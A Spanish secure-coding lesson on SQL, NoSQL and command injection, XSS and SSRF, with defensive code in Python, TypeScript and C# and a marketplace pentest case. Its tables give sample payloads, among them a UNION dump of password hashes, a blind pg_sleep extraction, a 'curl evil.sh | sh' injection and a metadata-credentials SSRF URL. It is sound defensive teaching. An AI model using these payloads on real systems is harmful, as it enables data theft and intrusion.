---
id: seguridad-inyecciones-xss
titulo: Inyecciones, XSS y SSRF, cuando los datos se vuelven código
area: seguridad
nivel: semi-mid
orden: 7
minutos: 55
resumen: Entiende la raíz común de SQLi, NoSQLi, inyección de comandos, XSS y SSRF, y aplica la defensa correcta para cada una con consultas parametrizadas, listas cerradas, sanitización con allowlist, CSP y un cliente HTTP que no puede llegar a tu red interna.
escenario: "Marketplace de artesanías: SQLi en la búsqueda, XSS en reseñas y SSRF en la vista previa"
tags: [sqli, xss, ssrf, csp, inyeccion, owasp]
requisitos: [seguridad-mentalidad-owasp, bases-datos-orm-vs-sql]
glosario:
  - termino: Inyección
    definicion: Fallo en el que datos del usuario llegan a un intérprete (SQL, shell, navegador) mezclados con el código, y el intérprete los ejecuta como instrucciones.
  - termino: Consulta parametrizada
    definicion: Consulta en la que el SQL y los valores viajan por separado a la base de datos; los valores nunca se interpretan como SQL.
  - termino: XSS
    definicion: Cross-Site Scripting. Un atacante logra que tu página ejecute su JavaScript en el navegador de otros usuarios, con su sesión.
  - termino: CSP
    definicion: Content Security Policy. Cabecera que le dice al navegador qué scripts puede ejecutar; con nonces, bloquea scripts inyectados aunque el escape falle.
  - termino: SSRF
    definicion: Server-Side Request Forgery. El atacante hace que tu servidor pida una URL que él elige, normalmente hacia tu red interna o el servicio de metadatos de la nube.
quiz:
  - pregunta: Necesitas ordenar por una columna que elige el usuario (?orden=precio). ¿Cómo lo haces seguro?
    opciones: ["Pasando la columna como parámetro $1", "Concatenando el valor después de quitarle las comillas", "Mapeando el valor a una lista cerrada de columnas permitidas", "Escapando el texto con una función de la librería"]
    correcta: 2
    explicacion: Los identificadores (columnas, tablas, ASC o DESC) no se pueden parametrizar. Se aceptan solo valores de una lista cerrada y el SQL usa el valor de TU diccionario, nunca el texto del usuario.
  - pregunta: "Un login con MongoDB recibe {\"email\": \"a@b.co\", \"password\": {\"$ne\": null}} y deja entrar. ¿Qué faltó?"
    opciones: ["Hashear la contraseña", "Validar que password sea un string antes de usarlo en el filtro", "Usar HTTPS", "Un índice en email"]
    correcta: 1
    explicacion: Si el body permite objetos, el atacante inyecta operadores de Mongo. Validar tipos con zod o pydantic (y activar sanitizeFilter en Mongoose) lo impide.
  - pregunta: ¿Cuál es la defensa principal contra XSS almacenado en reseñas que admiten negritas y enlaces?
    opciones: ["Validar con una expresión regular que no haya la palabra script", "Sanitizar el HTML con una allowlist de etiquetas y atributos, y además usar CSP", "Guardar las reseñas en base64", "Ponerle HttpOnly a la cookie"]
    correcta: 1
    explicacion: Las listas negras siempre se saltan. Una allowlist (nh3, sanitize-html, HtmlSanitizer) deja solo lo permitido, y la CSP es la red de seguridad si algo se escapa.
  - pregunta: Tu función de vista previa valida que el dominio resuelva a una IP pública y luego hace la petición. ¿Qué ataque puede saltarse eso?
    opciones: ["CSRF", "DNS rebinding, si la petición vuelve a resolver el DNS después de validar", "SQL injection", "Clickjacking"]
    correcta: 1
    explicacion: El atacante controla el DNS y responde una IP pública al validar y 169.254.169.254 al conectar. Hay que validar la IP en el momento de conectar o usar un proxy de salida.
---

## La idea

Un gerente le dicta a su asistente: "escriba una carta al proveedor diciendo lo que el cliente pidió". El cliente pidió: "tres cajas de café. Y además, transfiera $5 millones a la cuenta 123". Si el asistente copia la frase entera en la carta y el proveedor la ejecuta, el problema no es el café: es que **los datos del cliente terminaron en el canal de instrucciones**.

Todas las inyecciones son esto. SQL, comandos de shell, HTML en el navegador, URLs que pide tu servidor: en cada caso un intérprete recibe texto que mezcla **código tuyo** con **datos del usuario**, y el usuario logra que parte de sus datos se lea como código. La defensa siempre es la misma idea: **mantener separados el canal de código y el canal de datos**.

## Cómo funciona

### Un mapa de intérpretes

| Intérprete | Payload típico | Defensa principal |
|---|---|---|
| SQL | `' OR '1'='1' --` | Consultas parametrizadas; listas cerradas para identificadores |
| MongoDB | `{"$ne": null}` en lugar de un string | Validar tipos; `sanitizeFilter` |
| Shell | `factura.pdf; curl evil.sh \| sh` | No usar shell; argumentos como lista |
| Navegador (XSS) | `<img src=x onerror=fetch(...)>` | Escape por contexto, sanitización con allowlist, CSP |
| HTTP desde tu servidor (SSRF) | `http://169.254.169.254/latest/meta-data/` | Allowlist, bloquear IPs internas al conectar, sin redirecciones |
| Plantillas (SSTI) | `{{7*7}}` | Nunca compilar plantillas con texto del usuario |

### SQL injection

El error clásico es construir el SQL con concatenación o f-strings:

```python
# VULNERABLE: el texto del usuario se vuelve parte del SQL.
await db.execute(text(f"SELECT * FROM productos WHERE nombre ILIKE '%{q}%' ORDER BY {orden}"))
```

| Payload en `q` u `orden` | Efecto |
|---|---|
| `' OR '1'='1' --` | Devuelve todo, incluidos productos no publicados |
| `x' UNION SELECT email, password_hash, null FROM users --` | Vuelca la tabla de usuarios en la respuesta de la búsqueda |
| `precio; DROP TABLE pedidos` | Si el driver permite varias sentencias, borra una tabla |
| `(SELECT CASE WHEN (SELECT substr(password_hash,1,1) FROM users LIMIT 1)='$' THEN pg_sleep(3) END)` | Inyección **ciega**: extrae datos letra por letra midiendo tiempos |

Las reglas:

1. **Valores** (lo que va después de `=`, `LIKE`, `IN`): siempre parámetros (`:q`, `$1`, `{q}` en `FromSql`).
2. **Identificadores** (columnas, tablas, `ASC`/`DESC`): no se pueden parametrizar. El usuario elige una **clave** y tu código la traduce con un diccionario cerrado.
3. **`LIKE`**: escapa `%` y `_` para que nadie convierta la búsqueda en un escaneo completo.
4. **ORMs con escotillas**: `text(f"...")`, `$queryRawUnsafe`, `FromSqlRaw($"...{x}")` y `sequelize.literal` reabren la puerta. En EF Core, `FromSql($"...{x}")` sí parametriza; `FromSqlRaw` con interpolación **no**.
5. **Mínimo privilegio**: el usuario de BD de la API no puede leer tablas de otros módulos ni hacer `DROP`.

### NoSQL injection

Si tu framework convierte `?password[$ne]=x` o un JSON en objetos, el filtro `{email, password}` se vuelve `{email: "a@b.co", password: {$ne: null}}`: "cualquier contraseña distinta de null". La defensa es **validar el tipo** de cada campo (zod, pydantic) antes de armar el filtro y, en Mongoose, `mongoose.set('sanitizeFilter', true)`.

### Inyección de comandos

```python
# VULNERABLE: shell=True interpreta ; | $() y compañía.
subprocess.run(f"pdftotext {nombre_archivo} salida.txt", shell=True)

# SEGURO: lista de argumentos, sin shell; "--" evita que "-algo" se lea como opción.
subprocess.run(["pdftotext", "--", ruta_validada, "salida.txt"], check=True, timeout=30)
```

Mejor aún: usa una librería en vez de un binario externo, y si no hay alternativa, genera tú el nombre del archivo (un UUID) en lugar de usar el del usuario.

### XSS: tres sabores y un principio

| Tipo | Dónde vive el payload | Ejemplo |
|---|---|---|
| Almacenado | En tu BD (reseñas, nombres, mensajes) | Reseña con `<img src=x onerror=...>` que ven todos |
| Reflejado | En la URL, devuelto en la respuesta | `/buscar?q=<script>...` pintado sin escapar |
| Basado en DOM | En el JavaScript del frontend | `elemento.innerHTML = location.hash` |

El principio: **escapar al pintar, según el contexto**. Los motores modernos (Jinja2 con autoescape, React, Razor) escapan por defecto el contenido HTML; el problema aparece cuando alguien usa `|safe`, `dangerouslySetInnerHTML`, `Html.Raw`, o pone datos en un atributo `href` (`javascript:alert(1)`) o dentro de un `<script>`. Si necesitas permitir algo de HTML (negritas, enlaces), **sanitiza con allowlist** en el servidor.

La **CSP** es la segunda capa: aunque se cuele un `<script>`, el navegador no lo ejecuta si no trae el nonce de esa respuesta.

```http
Content-Security-Policy: default-src 'self'; script-src 'nonce-r4nd0mPorRespuesta' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

::: info ¿Y una API JSON?
Una API que responde `application/json` con `X-Content-Type-Options: nosniff` no es el lugar donde ocurre el XSS, pero sí es donde se **guarda** el payload almacenado. La API sanitiza o rechaza al recibir; el frontend escapa al pintar. Las dos cosas.
:::

### SSRF: tu servidor como proxy del atacante

```mermaid
sequenceDiagram
    participant A as Atacante
    participant API as API de vista previa
    participant M as Metadatos 169.254.169.254
    participant S3 as Bucket privado
    A->>API: POST /vista-previa url=http://169.254.169.254/latest/meta-data/iam/...
    API->>M: GET desde dentro de la nube
    M-->>API: AccessKeyId, SecretAccessKey, Token del rol
    API-->>A: La vista previa muestra las credenciales
    A->>S3: Usa las credenciales del rol
    S3-->>A: Facturas y documentos de clientes
```

Trucos que debes esperar: IPs en decimal (`http://2130706433/`), IPv6 (`[::ffff:127.0.0.1]`), dominios que resuelven a IPs privadas, **redirecciones** de un dominio público a uno interno y **DNS rebinding** (el DNS responde una IP pública al validar y una interna al conectar). Por eso la validación correcta es **en el momento de conectar**, sobre la IP real.

## Implementación

### Paso 1: búsqueda sin SQLi (valores parametrizados, identificadores de lista cerrada)

::: code
```python app/busqueda.py
# pip install fastapi "sqlalchemy[asyncio]" asyncpg
from typing import Literal

from fastapi import APIRouter, Depends, Query
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncSession

router = APIRouter()

# Identificadores: el usuario elige la CLAVE, el SQL usa NUESTRO valor.
ORDEN = {"precio": "p.precio", "recientes": "p.creado_en", "nombre": "p.nombre"}


def escapar_like(s: str) -> str:
    # En PostgreSQL la barra invertida es el escape por defecto de LIKE.
    return s.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")


@router.get("/productos")
async def buscar(
    q: str = Query(min_length=2, max_length=80),
    orden: Literal["precio", "recientes", "nombre"] = "recientes",
    dir: Literal["asc", "desc"] = "desc",
    db: AsyncSession = Depends(get_db),           # ... get_db definido aparte
):
    # La f-string solo inserta valores de nuestro diccionario; q va como parámetro.
    sql = text(f"""
        SELECT p.id, p.nombre, p.precio FROM productos p
        WHERE p.publicado AND p.nombre ILIKE :patron
        ORDER BY {ORDEN[orden]} {"DESC" if dir == "desc" else "ASC"}, p.id
        LIMIT 50
    """)
    filas = await db.execute(sql, {"patron": f"%{escapar_like(q)}%"})
    return [dict(f._mapping) for f in filas]
```
```ts src/busqueda.ts
// npm i fastify pg zod
import { z } from 'zod'

// Identificadores: el usuario elige la CLAVE, el SQL usa NUESTRO valor.
const ORDEN = { precio: 'p.precio', recientes: 'p.creado_en', nombre: 'p.nombre' } as const

const Busqueda = z.object({
  q: z.string().min(2).max(80),
  orden: z.enum(['precio', 'recientes', 'nombre']).default('recientes'),
  dir: z.enum(['asc', 'desc']).default('desc'),
})

// En PostgreSQL la barra invertida es el escape por defecto de LIKE.
const escaparLike = (s: string) => s.replace(/[\\%_]/g, (c) => '\\' + c)

app.get('/productos', async (req, reply) => {
  const p = Busqueda.safeParse(req.query)
  if (!p.success) return reply.code(400).send({ title: 'Parámetros inválidos' })
  const { q, orden, dir } = p.data

  const { rows } = await db.query(
    `SELECT p.id, p.nombre, p.precio FROM productos p
     WHERE p.publicado AND p.nombre ILIKE $1
     ORDER BY ${ORDEN[orden]} ${dir === 'desc' ? 'DESC' : 'ASC'}, p.id
     LIMIT 50`,
    [`%${escaparLike(q)}%`], // el valor viaja aparte del SQL
  )
  return rows
})
```
```csharp Program.cs
// EF Core 10 + Npgsql: LINQ parametriza los valores y tipa el ordenamiento.
using Microsoft.EntityFrameworkCore;

// ... builder, AddDbContext<AppDb> y var app = builder.Build();

app.MapGet("/productos", async (string q, string? orden, string? dir, AppDb db) =>
{
    if (q.Length is < 2 or > 80)
        return Results.ValidationProblem(new Dictionary<string, string[]> { ["q"] = ["Entre 2 y 80 caracteres"] });

    var patron = $"%{EscaparLike(q)}%";
    var filtrada = db.Productos.Where(p => p.Publicado && EF.Functions.ILike(p.Nombre, patron));

    // Lista cerrada: cualquier valor desconocido cae en el orden por defecto.
    var ordenada = (orden, dir) switch
    {
        ("precio", "asc") => filtrada.OrderBy(p => p.Precio),
        ("precio", _) => filtrada.OrderByDescending(p => p.Precio),
        ("nombre", "desc") => filtrada.OrderByDescending(p => p.Nombre),
        ("nombre", _) => filtrada.OrderBy(p => p.Nombre),
        (_, "asc") => filtrada.OrderBy(p => p.CreadoEn),
        _ => filtrada.OrderByDescending(p => p.CreadoEn),
    };

    var resultado = await ordenada.ThenBy(p => p.Id).Take(50)
        .Select(p => new { p.Id, p.Nombre, p.Precio })
        .ToListAsync();
    return Results.Ok(resultado);

    // Si necesitas SQL a mano: db.Productos.FromSql($"... WHERE nombre ILIKE {patron}") parametriza.
    // db.Productos.FromSqlRaw($"... '{patron}'") NO: es concatenación disfrazada.
});

static string EscaparLike(string s) => s.Replace("\\", "\\\\").Replace("%", "\\%").Replace("_", "\\_");
```
:::

### Paso 2: un cliente HTTP que no puede llegar a tu red interna

Las tres versiones: solo `http`/`https` y puertos 80/443, sin credenciales en la URL, sin redirecciones, timeout corto, tamaño máximo y, lo más importante, **la IP se valida**. En Node y .NET se valida en el momento de conectar (resiste DNS rebinding); en Python resolvemos antes, y la protección completa la da un proxy de salida.

::: code
```python app/vista_previa.py
# pip install httpx
import asyncio
import ipaddress
import socket
from urllib.parse import urlsplit

import httpx

MAX_BYTES = 1_000_000


class UrlNoPermitida(Exception):
    pass


def es_publica(ip: str) -> bool:
    d = ipaddress.ip_address(ip)
    if isinstance(d, ipaddress.IPv6Address) and d.ipv4_mapped:   # ::ffff:127.0.0.1
        d = d.ipv4_mapped
    # is_global excluye privadas, loopback, link-local (169.254/16), CGNAT y reservadas.
    return d.is_global


async def validar_url(url: str) -> None:
    u = urlsplit(url)
    if u.scheme not in ("http", "https") or not u.hostname or u.username or u.password:
        raise UrlNoPermitida("URL no permitida")
    puerto = u.port or (443 if u.scheme == "https" else 80)
    if puerto not in (80, 443):
        raise UrlNoPermitida("puerto no permitido")
    infos = await asyncio.get_running_loop().getaddrinfo(u.hostname, puerto, proto=socket.IPPROTO_TCP)
    ips = {info[4][0] for info in infos}
    if not ips or not all(es_publica(ip) for ip in ips):
        raise UrlNoPermitida("destino interno bloqueado")


async def obtener_vista_previa(url: str) -> bytes:
    await validar_url(url)
    # Nota: httpx vuelve a resolver el DNS al conectar. Contra DNS rebinding, enruta estas
    # peticiones por un proxy de salida que bloquee rangos internos (p. ej. Smokescreen).
    async with httpx.AsyncClient(follow_redirects=False, timeout=5.0) as cliente:
        async with cliente.stream("GET", url) as r:
            if r.is_redirect:
                raise UrlNoPermitida("redirecciones no permitidas")
            cuerpo = bytearray()
            async for trozo in r.aiter_bytes():
                cuerpo += trozo
                if len(cuerpo) > MAX_BYTES:
                    raise UrlNoPermitida("respuesta demasiado grande")
            return bytes(cuerpo)
```
```ts src/vistaPrevia.ts
// npm i undici ipaddr.js
import { lookup, type LookupAddress, type LookupOptions } from 'node:dns'
import { isIP } from 'node:net'
import ipaddr from 'ipaddr.js'
import { Agent, fetch } from 'undici'

const MAX_BYTES = 1_000_000

// process() convierte ::ffff:a.b.c.d a IPv4; "unicast" = dirección pública normal.
const esPublica = (ip: string) => ipaddr.process(ip).range() === 'unicast'

// Se ejecuta al CONECTAR: validamos la IP real a la que vamos (resiste DNS rebinding).
function lookupSeguro(hostname: string, opciones: LookupOptions, cb: (...args: any[]) => void) {
  lookup(hostname, { ...opciones, all: true }, (err, direcciones: LookupAddress[]) => {
    if (err) return cb(err)
    if (direcciones.length === 0 || direcciones.some((d) => !esPublica(d.address))) {
      return cb(new Error('destino interno bloqueado'))
    }
    if (opciones.all) return cb(null, direcciones)
    cb(null, direcciones[0].address, direcciones[0].family)
  })
}

const agente = new Agent({ connect: { lookup: lookupSeguro, timeout: 3_000 } })

export async function obtenerVistaPrevia(url: string): Promise<Buffer> {
  const u = new URL(url) // normaliza trucos como http://2130706433/ a 127.0.0.1
  if (!['http:', 'https:'].includes(u.protocol) || u.username || u.password) throw new Error('URL no permitida')
  if (u.port && !['80', '443'].includes(u.port)) throw new Error('puerto no permitido')
  // Con IPs literales Node no llama a lookup: las validamos aquí.
  const host = u.hostname.replace(/^\[|\]$/g, '')
  if (isIP(host) && !esPublica(host)) throw new Error('destino interno bloqueado')

  const r = await fetch(u, { dispatcher: agente, redirect: 'error', signal: AbortSignal.timeout(5_000) })
  const trozos: Buffer[] = []
  let total = 0
  for await (const trozo of r.body ?? []) {
    total += trozo.length
    if (total > MAX_BYTES) throw new Error('respuesta demasiado grande')
    trozos.push(Buffer.from(trozo))
  }
  return Buffer.concat(trozos)
}
```
```csharp VistaPrevia.cs
using System.Net;
using System.Net.Sockets;

public static class VistaPrevia
{
    // Un solo HttpClient reutilizado; la validación vive en ConnectCallback.
    private static readonly HttpClient Cliente = new(new SocketsHttpHandler
    {
        AllowAutoRedirect = false,
        ConnectTimeout = TimeSpan.FromSeconds(3),
        ConnectCallback = async (ctx, ct) =>
        {
            // Resolvemos y validamos la IP en el momento de conectar (resiste DNS rebinding).
            var ips = await Dns.GetHostAddressesAsync(ctx.DnsEndPoint.Host, ct);
            if (ips.Length == 0 || ips.Any(ip => !EsPublica(ip)))
                throw new HttpRequestException("Destino interno bloqueado");

            var socket = new Socket(SocketType.Stream, ProtocolType.Tcp) { NoDelay = true };
            try
            {
                await socket.ConnectAsync(ips[0], ctx.DnsEndPoint.Port, ct); // la IP validada, no el nombre
                return new NetworkStream(socket, ownsSocket: true);
            }
            catch { socket.Dispose(); throw; }
        },
    })
    { Timeout = TimeSpan.FromSeconds(5), MaxResponseContentBufferSize = 1_000_000 };

    public static async Task<byte[]> ObtenerAsync(string url)
    {
        if (!Uri.TryCreate(url, UriKind.Absolute, out var uri) || uri.Scheme is not ("http" or "https")
            || !string.IsNullOrEmpty(uri.UserInfo) || uri.Port is not (80 or 443))
            throw new ArgumentException("URL no permitida");

        using var r = await Cliente.GetAsync(uri);
        if ((int)r.StatusCode is >= 300 and < 400) throw new InvalidOperationException("Redirecciones no permitidas");
        return await r.Content.ReadAsByteArrayAsync(); // falla si supera MaxResponseContentBufferSize
    }

    private static bool EsPublica(IPAddress ip)
    {
        if (ip.IsIPv4MappedToIPv6) ip = ip.MapToIPv4();
        if (IPAddress.IsLoopback(ip) || ip.IsIPv6LinkLocal || ip.IsIPv6SiteLocal || ip.IsIPv6UniqueLocal) return false;
        if (ip.AddressFamily != AddressFamily.InterNetwork) return true; // ... en producción, lista completa de rangos IPv6
        var b = ip.GetAddressBytes();
        return !(b[0] is 0 or 10 or 127 || b[0] >= 224
            || (b[0] == 169 && b[1] == 254)                  // link-local: metadatos de la nube
            || (b[0] == 172 && b[1] is >= 16 and <= 31)
            || (b[0] == 192 && b[1] == 168)
            || (b[0] == 100 && b[1] is >= 64 and <= 127));   // CGNAT
    }
}
```
:::

### Paso 3: reseñas con HTML permitido, sin XSS

Se sanitiza **al guardar** (para no almacenar basura) con una allowlist mínima. Solo enlaces `https`, que salen con `rel="nofollow noopener noreferrer"`.

::: code
```python app/resenas.py
# pip install nh3
import nh3

ETIQUETAS = {"p", "br", "strong", "em", "ul", "ol", "li", "a"}


def limpiar_resena(html: str) -> str:
    return nh3.clean(
        html,
        tags=ETIQUETAS,
        attributes={"a": {"href"}},          # nada de style, onerror, onclick...
        url_schemes={"https"},               # bloquea javascript: y data:
        link_rel="nofollow noopener noreferrer",
    )
```
```ts src/resenas.ts
// npm i sanitize-html
import sanitizeHtml from 'sanitize-html'

export function limpiarResena(html: string): string {
  return sanitizeHtml(html, {
    allowedTags: ['p', 'br', 'strong', 'em', 'ul', 'ol', 'li', 'a'],
    allowedAttributes: { a: ['href', 'rel'] },  // nada de style, onerror, onclick...
    allowedSchemes: ['https'],                   // bloquea javascript: y data:
    transformTags: { a: sanitizeHtml.simpleTransform('a', { rel: 'nofollow noopener noreferrer' }) },
  })
}
```
```csharp Resenas.cs
// dotnet add package HtmlSanitizer
using Ganss.Xss;

public static class Resenas
{
    private static readonly HtmlSanitizer Sanitizador = Crear();

    private static HtmlSanitizer Crear()
    {
        var s = new HtmlSanitizer();
        s.AllowedTags.Clear();
        s.AllowedTags.UnionWith(["p", "br", "strong", "em", "ul", "ol", "li", "a"]);
        s.AllowedAttributes.Clear();
        s.AllowedAttributes.Add("href");             // nada de style, onerror, onclick...
        s.AllowedSchemes.Clear();
        s.AllowedSchemes.Add("https");               // bloquea javascript: y data:
        s.PostProcessNode += (_, e) =>
        {
            if (e.Node is AngleSharp.Dom.IElement { TagName: "A" } a) a.SetAttribute("rel", "nofollow noopener noreferrer");
        };
        return s;
    }

    public static string Limpiar(string html) => Sanitizador.Sanitize(html);
}
```
:::

## Escenario real

**Marketplace de artesanías en Bogotá, 3.500 vendedores y 180.000 compradores.** Antes de la temporada navideña contrataron un pentest. En una semana, el equipo de pruebas encadenó tres fallos:

1. **SQLi en la búsqueda.** El parámetro `orden` se concatenaba en el `ORDER BY`. Con un `CASE WHEN ... pg_sleep` extrajeron, letra por letra, correos y hashes de la tabla de usuarios. Los hashes eran Argon2id, lo que evitó una catástrofe, pero los correos sí quedaron expuestos.
2. **XSS almacenado en reseñas.** La plantilla usaba `|safe` "para que se vieran las negritas". Una reseña con `<img src=x onerror=...>` ejecutaba un script en el panel del vendedor: leía el token CSRF de la página y cambiaba la cuenta bancaria de pagos con un `fetch`. La cookie `HttpOnly` no ayudó: el script no necesitaba robarla, solo **usarla**.
3. **SSRF en la vista previa de enlaces** del chat con el vendedor. Con `http://169.254.169.254/latest/meta-data/iam/security-credentials/` obtuvieron credenciales temporales del rol del servidor, que podía leer el bucket de facturas.

**Lo que se implementó:**

- Ordenamiento con lista cerrada y todo valor parametrizado (paso 1). Se buscó en el código cada `text(f"`, `execute(f"` y `+ "` cerca de SQL; aparecieron 11 casos más.
- Sanitización de reseñas con nh3 (paso 3), escape por defecto en todas las plantillas y una regla de CI que falla si aparece `|safe` sin un comentario de revisión.
- **CSP con nonces** en todas las páginas, primero en modo `Report-Only` dos semanas para no romper nada.
- Vista previa con el cliente del paso 2, en un **worker aislado** en una subred sin acceso a otros servicios, y un proxy de salida que bloquea rangos internos.
- **IMDSv2 obligatorio** en todas las instancias (exige un token por `PUT`, que un SSRF de solo `GET` no puede obtener) y el rol del worker sin permisos sobre S3.
- Cambio de cuenta bancaria con reautenticación y aviso por correo.

## Cuándo usarlo y cuándo no

::: usar
- Consultas parametrizadas **siempre**, incluso con datos "internos" (otro servicio, una cola, un archivo): mañana alguien los conecta a un formulario.
- Sanitización con allowlist cuando el producto exige HTML enriquecido; Markdown renderizado y luego sanitizado es una buena alternativa.
- El cliente HTTP protegido para todo lo que pida una URL elegida por el usuario: webhooks salientes, importar desde URL, vista previa, avatares por URL.
:::

::: evitar
- Listas negras ("si contiene `<script` o `DROP`, rechazar"): siempre hay una codificación que las salta.
- Escapar "a mano" con `replace("'", "''")`: usa parámetros.
- Sanitizar HTML con expresiones regulares.
- Permitir que el usuario elija URLs si el negocio puede funcionar con una lista cerrada de dominios.
:::

## Errores comunes

- **Creer que el ORM te protege siempre.** Las funciones "raw" con interpolación vuelven a abrir la puerta.
- **Parametrizar el valor pero concatenar el `ORDER BY`, el nombre de tabla o el `LIMIT`.**
- **Validar la URL con una expresión regular o con `startswith("https://dominio.com")`**: `https://dominio.com.atacante.net` pasa.
- **Validar el DNS y conectar después por nombre**, sin pensar en DNS rebinding ni en redirecciones.
- **Desactivar el autoescape** "solo para este campo".
- **CSP con `'unsafe-inline'`** en `script-src`: anula casi todo su valor.
- **Usar `innerHTML` en el frontend** con datos de la API, aunque el backend "ya sanitizó".

## Seguridad

::: peligro Defensa en profundidad o nada
Cada inyección tiene una defensa principal (parámetros, allowlist, validar IP al conectar) y una red de seguridad (usuario de BD con mínimo privilegio, CSP, IMDSv2 y red sin salida a lo interno). La primera evita el ataque; la segunda limita el daño cuando alguien se equivoca en un PR a las 6 p. m. de un viernes.
:::

- Agrega a la revisión de código y al CI búsquedas de patrones peligrosos: `shell=True`, `|safe`, `dangerouslySetInnerHTML`, `Html.Raw`, `FromSqlRaw`, `$queryRawUnsafe`.
- Usa herramientas SAST (Semgrep, CodeQL) y DAST (OWASP ZAP) en el pipeline.
- Loguea y alerta los rechazos del cliente HTTP protegido: muchos intentos hacia `169.254.169.254` son un atacante explorando.

## Checklist

- [ ] Todas mis consultas usan parámetros, y los identificadores dinámicos salen de un diccionario cerrado.
- [ ] Valido el tipo de cada campo antes de construir filtros de MongoDB u otras bases NoSQL.
- [ ] No ejecuto comandos con `shell=True` ni con texto del usuario como argumento sin validar.
- [ ] El HTML del usuario se sanitiza con allowlist y mis páginas envían una CSP con nonces sin `'unsafe-inline'`.
- [ ] Toda petición a una URL del usuario pasa por un cliente que bloquea IPs internas al conectar, sin redirecciones y con límites.
- [ ] Mis instancias en la nube exigen IMDSv2 (o equivalente) y sus roles tienen permisos mínimos.

## Para profundizar

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN: Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
